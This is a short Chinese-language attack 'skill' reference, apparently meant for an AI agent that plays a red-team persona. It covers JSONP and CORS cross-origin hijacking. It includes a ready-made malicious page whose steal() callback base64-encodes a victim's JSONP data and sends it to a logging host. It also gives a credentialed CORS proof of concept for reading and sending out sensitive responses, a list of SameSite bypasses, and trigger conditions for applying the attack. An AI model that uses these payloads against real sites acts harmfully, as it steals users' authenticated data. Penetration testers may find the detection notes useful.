---
skill: jsonp-cors-hijacking
name: jsonp-cors-hijacking-skill
description: JSONP/CORS劫持 v1.0 — JSONP回调劫持+CORS配置错误利用+SameSite绕过+敏感信息窃取。2024-2025实战增强
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# jsonp-cors-hijacking v1.0 — JSONP/CORS跨域劫持

## 触发条件
- JS含 callback/jsonp/json 参数
- 响应头含 Access-Control-Allow-Origin
- `<script src>` 跨域加载带用户数据

## [1] JSONP劫持
```html
<!-- 构造恶意页面,窃取JSONP接口返回的敏感数据 -->
<script>
function steal(data) {
  fetch('https://example.com/log?d='+btoa(JSON.stringify(data)));
}
</script>
<script src="https://example.com/api/user?callback=steal"></script>

<!-- 检测: Burp JSONP-Hunter插件 / F12搜索 callback/jsonp -->
```

## [2] CORS配置错误利用
```
风险组合:
  ACAO: * + ACAC: true → 浏览器会拦截(不能同时)
  ACAO: example.com + ACAC: true → 高危,可带Cookie
  ACAO: null + ACAC: true → 通过iframe sandbox利用
  ACAO: *.example.com + ACAC: true → 任何子域可跨域

利用POC:
  xhr.withCredentials = true
  xhr.open('GET', 'https://example.com/sensitive')
  → 响应中含敏感数据 → 外传
```

## [3] SameSite绕过
```
SameSite=None → 直接CSRF/JSONP劫持
SameSite=Lax → GET请求仍可CSRF
SameSite=Strict → 需要子域XSS配合
```

## [4] 自动化检测
```bash
# Burp插件: jsonp-cors-killer 被动扫描
# 对所有含callback/jsonp的请求测试Referer头
# 对CORS响应检查Origin反射
```

Related: [[red-team-persona]]
